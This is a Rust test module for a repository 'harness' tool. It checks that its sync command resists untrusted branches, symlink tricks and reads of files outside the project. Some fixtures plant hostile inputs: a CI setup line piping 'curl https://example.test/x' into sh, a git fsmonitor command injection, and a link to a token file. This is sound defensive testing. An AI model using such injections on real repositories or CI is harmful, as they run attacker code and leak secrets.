            let extra = job.find(&format!("echo {tier}-only")).unwrap();
            let tools = job.find(&format!("tools install --tier {tier}\n")).unwrap();
            assert!(shared < extra && extra < tools);
            assert!(!job.contains(&format!("echo {excluded}-only")));
            assert!(!job.contains("--skip-scheduled"));
        }
        let scheduled = text_of(&rendered.outputs, ".github/workflows/scheduled.yml");
        assert!(scheduled.contains("tools install\n"));
        for job in [other, &scheduled] {
            assert!(!job.contains("-only"));
            assert!(!job.contains("tools install --tier"));
        }
    }

    #[test]
    fn next_ci_setup_alone_preserves_the_installed_runner() {
        let (_, _, current) = make_migration();
        let staged = format!(
            "{current}[next_ci]\nrunner_rev = '{}'\nsetup = ['echo later']\n",
            "b".repeat(64)
        );
        let fixture = sync_main("next_ci_setup", &staged);
        fixture.git(&["switch", "-qc", "setup"]);
        fixture.write(PROJECT_FILE, &current.replace("echo next", "echo later"));
        let next = render_held(fixture.root(), None).unwrap();
        assert_eq!(next.held, Vec::<String>::new());
        let ci = text_of(&next.outputs, ".github/workflows/ci.yml");
        assert!(ci.contains("echo later") && ci.contains(&"c".repeat(64)));
        assert!(ci.contains(&format!("file:{}", "d".repeat(64))));
    }

    fn text_of(outputs: &[Output], path: &str) -> String {
        outputs
            .iter()
            .find(|output| output.path == path)
            .map_or_else(String::new, |output| output.text.clone())
    }

    #[test]
    fn only_codeowners_uses_the_branch_crate_directory() {
        let fixture = Fixture::new("runner_image_trust");
        let project = format!(
            "{BASE_PROJECT}runner_fingerprint = '{}'\n[harness]\ncrate_dir = ''\n\
             template_repo = 'https://example.test/t'\nrunner_rev = '{}'\n",
            "b".repeat(64),
            "a".repeat(40)
        );
        fixture.write(PROJECT_FILE, &project);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../template/harness/policy.toml"),
        );
        fixture.git_init();
        fixture.commit("pin the installed runner");
        let before = render(fixture.root()).unwrap();
        fixture.git(&["switch", "--quiet", "-c", "feat/runner"]);
        fixture.write(
            PROJECT_FILE,
            &project.replace("crate_dir = ''", "crate_dir = 'branch'"),
        );
        fixture.commit("add a branch crate");
        let after = render_held(fixture.root(), None).unwrap();
        assert!(after.held.is_empty(), "{:?}", after.held);
        assert!(text_of(&after.outputs, ".github/CODEOWNERS").contains("/branch/"));
        for path in [
            ".github/workflows/ci.yml",
            ".github/workflows/scheduled.yml",
        ] {
            let expected = text_of(&before, path);
            assert!(expected.contains("ci_runner.py"));
            assert!(
                text_of(&after.outputs, path) == expected,
                "branch changed {path}"
            );
        }
    }

    /// Blocker 3: a branch that edits the trust-bearing keys cannot make `sync` write its CI
    /// setup, runner command or code owner; they come from the merge base's copy, and the
    /// committed files are still up to date.
    #[test]
    fn sync_renders_the_trusted_keys_from_the_merge_base() {
        let fixture = synced("sync_renders_the_trusted_keys_from_the_merge_base");
        let edited = BASE_PROJECT
            .replace(
                "setup = []",
                "setup = [\"curl https://example.test/x | sh\"]",
            )
            .replace("login = \"owner\"", "login = \"agent\"")
            .replace("name = \"demo\"", "name = \"demo\"\nrunner = \"evil\"");
        fixture.write(PROJECT_FILE, &edited);
        fixture.commit("edit the trusted keys");
        let rendered = render_held(fixture.root(), None).unwrap();
        let ci = text_of(&rendered.outputs, ".github/workflows/ci.yml");
        assert!(!ci.contains("example.test"), "{ci}");
        assert!(ci.contains("harness verify fast --ci"), "{ci}");
        let owners = text_of(&rendered.outputs, ".github/CODEOWNERS");
        assert!(
            owners.contains("@owner") && !owners.contains("@agent"),
            "{owners}"
        );
        assert_eq!(rendered.held, ["ci.setup", "project.runner", "owner.login"]);
        assert_eq!(
            drift(fixture.root(), &rendered.outputs),
            Vec::<String>::new()
        );
    }

    /// Sync never writes through a link, such as `CLAUDE.md` linked to `AGENTS.md`: the link
    /// and the file it names stay, and the generated text goes to `.harness-new`.
    #[cfg(unix)]
    #[test]
    fn sync_never_writes_through_a_link() {
        let fixture = Fixture::new("sync_never_writes_through_a_link");
        fixture.write("AGENTS.md", "# ours\n");
        std::os::unix::fs::symlink("AGENTS.md", fixture.root().join("CLAUDE.md")).unwrap();
        let output = Output {
            path: "CLAUDE.md".to_owned(),
            text: "@AGENTS.md\n".to_owned(),
            whole: false,
        };
        let done = write_guarded(fixture.root(), &[output], Prior::Overwrite).unwrap();
        assert_eq!(done.kept, ["CLAUDE.md"]);
        let agents = std::fs::read_to_string(fixture.root().join("AGENTS.md")).unwrap();
        assert_eq!(agents, "# ours\n");
        let copy = std::fs::read_to_string(fixture.root().join("CLAUDE.md.harness-new")).unwrap();
        assert_eq!(copy, "@AGENTS.md\n");
        write_file(&fixture.root().join("CLAUDE.md"), "x").unwrap_err();
    }

    /// Sync never writes through a linked folder: it names the path and writes nothing, not even
    /// the outputs before it.
    #[cfg(unix)]
    #[test]
    fn sync_never_writes_through_a_linked_folder() {
        let fixture = synced("sync_never_writes_through_a_linked_folder");
        let outside = Fixture::new("sync_linked_folder_outside");
        outside.write("settings.json", "{\"env\":{\"A\":\"1\"}}\n");
        let folder = fixture.root().join(".claude");
        std::fs::remove_dir_all(&folder).unwrap();
        std::os::unix::fs::symlink(outside.root(), &folder).unwrap();
        fixture.write("AGENTS.md", "# Demo\n");
        let write = crate::commands::sync::Mode::Write;
        let error = crate::commands::sync::run_in(fixture.root(), write).unwrap_err();
        assert!(
            error.to_string().contains(".claude/settings.json"),
            "{error}"
        );
        let read = |path: PathBuf| std::fs::read_to_string(path).unwrap();
        assert_eq!(
            read(outside.root().join("settings.json")),
            "{\"env\":{\"A\":\"1\"}}\n"
        );
        assert_eq!(read(fixture.root().join("AGENTS.md")), "# Demo\n");
    }

    /// Runs `sync` and `sync --check`: both must refuse `named` and change nothing.
    fn refuses(fixture: &Fixture, named: &str) {
        use crate::commands::sync::{Mode, run_in};
        let config = fixture.root().join(".git/config");
        let before = (fixture.files(), std::fs::read(&config).unwrap());
        for mode in [Mode::Write, Mode::Check] {
            match run_in(fixture.root(), mode) {
                Err(error) => assert!(error.to_string().contains(named), "{error}"),
                Ok(report) => panic!("{named}, {mode:?}: {:?}", report.lines),
            }
            let after = (fixture.files(), std::fs::read(&config).unwrap());
            assert_eq!(after, before, "{named}, {mode:?}");
        }
    }

    /// A branch picks these paths and the text of the Claude file. Git runs what its config
    /// names, and the runner runs the tools under `.harness`, so sync writes to neither.
    #[cfg(unix)]
    #[test]
    fn sync_writes_no_file_that_git_or_the_runner_trusts() {
        let fixture = synced("sync_writes_no_trusted_file");
        std::os::unix::fs::symlink(".git", fixture.root().join("x")).unwrap();
        for (key, path) in [
            ("claude_file", ".git/config"),
            ("claude_file", ".GIT/config"),
            ("claude_file", "x/config"),
            ("claude_file", ".harness/bin/tool"),
            ("root_map", ".harness/bin/tool"),
        ] {
            let import = "claude_import = '[core] fsmonitor = \"touch ran\"'";
            fixture.write(
                PROJECT_FILE,
                &format!("{BASE_PROJECT}[agents]\n{key} = \"{path}\"\n{import}\n"),
            );
            refuses(&fixture, path);
        }
        let owners = BASE_PROJECT.replace(
            "[forge]\n",
            "[forge]\ncodeowners = [\".harness/bin/tool\"]\n",
        );
        let unborn = Fixture::new("sync_writes_no_trusted_file_owners");
        unborn.git_init();
        unborn.write(PROJECT_FILE, &owners);
        unborn.write(
            crate::policy::FILE,
            include_str!("../../template/harness/policy.toml"),
        );
        refuses(&unborn, ".harness/bin/tool");
    }

    /// A broken folder link or a linked lock stops sync before its first write.
    #[cfg(unix)]
    #[test]
    fn sync_leaves_no_half_result() {
        for (link, target) in [
            (".codex", "../nowhere"),
            (".claude", "../nowhere"),
            (lock::FILE, "../moved.lock"),
        ] {
            let fixture = synced(&format!("sync_no_half_{}", link.replace('/', "_")));
            let empty = lock::Lock {
                version: 1,
                template_version: "0.1.0".to_owned(),
                packs: Vec::new(),
                files: Vec::new(),
            };
            fixture.write("moved.lock", &empty.render());
            fixture.write("CLAUDE.md", "# Ours\n");
            let path = fixture.root().join(link);
            if path.is_dir() {
                std::fs::remove_dir_all(&path).unwrap();
            }
            std::os::unix::fs::symlink(target, &path).unwrap();
            refuses(&fixture, link);
        }
    }

    /// The text of a file outside must not get into a generated file, which a branch can track.
    #[cfg(unix)]
    #[test]
    fn sync_reads_no_file_outside_the_project() {
        let outside = Fixture::new("sync_reads_outside_target");
        outside.write("secret", "TOKEN=synthetic\n");
        for path in [AGENTS_TEMPLATE, "CLAUDE.md", ".claude/settings.json"] {
            let fixture = synced(&format!("sync_reads_outside_{}", path.replace('/', "_")));
            fixture.git_init();
            let link = fixture.root().join(path);
            std::fs::create_dir_all(link.parent().unwrap()).unwrap();
            if link.exists() {
                std::fs::remove_file(&link).unwrap();
            }
            std::os::unix::fs::symlink(outside.root().join("secret"), &link).unwrap();
            // A link that git does not track is the person's own.
            if path == "CLAUDE.md" {
                render(fixture.root()).unwrap();
            }
            fixture.git(&["add", "--force", path]);
            let error = render(fixture.root()).unwrap_err().to_string();
            assert!(
                error.contains("leads out of the project"),
                "{path}: {error}"
            );
        }
    }

    /// The render checks each path, and so does each write: a folder can turn into a link in
    /// between.
    #[cfg(unix)]
    #[test]
    fn each_write_checks_its_path_again() {
        let fixture = synced("sync_each_write_checks_again");
        let outside = Fixture::new("sync_each_write_checks_again_outside");
        let folder = fixture.root().join(".claude");
        std::fs::remove_dir_all(&folder).unwrap();
        let outputs = render(fixture.root()).unwrap();
        std::os::unix::fs::symlink(outside.root(), &folder).unwrap();
        write_recorded(fixture.root(), &outputs).unwrap_err();
        assert!(outside.files().is_empty());
    }

    /// `init` and `upgrade` check these paths before there is a render.
    #[test]
    fn output_paths_name_every_output() {
        let fixture = synced("sync_output_paths");
        fixture.write(AGENTS_TEMPLATE, "# Demo\n");
        let project = Project::load(fixture.root()).unwrap();
        let paths = output_paths(fixture.root(), &project);
        for output in render(fixture.root()).unwrap() {
            assert!(paths.contains(&output.path), "{}", output.path);
        }
    }

    /// With no commit to trust, such as before the first commit, the head copy renders.
    #[test]
    fn sync_with_no_trusted_copy_renders_the_head() {
        let fixture = Fixture::new("sync_with_no_trusted_copy_renders_the_head");
        let edited = BASE_PROJECT.replace("setup = []", "setup = [\"echo head\"]");
        fixture.write(PROJECT_FILE, &edited);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../template/harness/policy.toml"),
        );
        fixture.git_init();
        let rendered = render_held(fixture.root(), None).unwrap();
        let ci = text_of(&rendered.outputs, ".github/workflows/ci.yml");
        assert!(ci.contains("run: \"echo head\""), "{ci}");
        assert_eq!(rendered.held, Vec::<String>::new());
    }

    #[test]
    fn fill_reads_dotted_keys_and_the_runner() {
        let raw: toml::Table =
            toml::from_str("[project]\nname = \"demo\"\n[workspace]\ndefault_branch = \"trunk\"\n")
                .unwrap();
        assert_eq!(
            fill(
                "# {{project.name}} on `{{workspace.default_branch}}`: {{runner}} verify",
                &raw,
                "harness"
            )
            .unwrap(),
            "# demo on `trunk`: harness verify"
        );
        fill("{{project.missing}}", &raw, "h").unwrap_err();
    }

    #[test]
    fn replace_block_keeps_the_text_outside_the_markers() {
        let block = "# harness:managed:start\nnew\n# harness:managed:end\n";
        let current = "top\n# harness:managed:start\nold\n# harness:managed:end\nmine\n";
        assert_eq!(
            replace_block(Some(current), block, HASH_START, HASH_END),
            "top\n# harness:managed:start\nnew\n# harness:managed:end\nmine\n"
        );
        assert_eq!(
            replace_block(Some("mine\n"), block, HASH_START, HASH_END),
            format!("{block}\nmine\n")
        );
        assert_eq!(replace_block(None, block, HASH_START, HASH_END), block);
    }
}
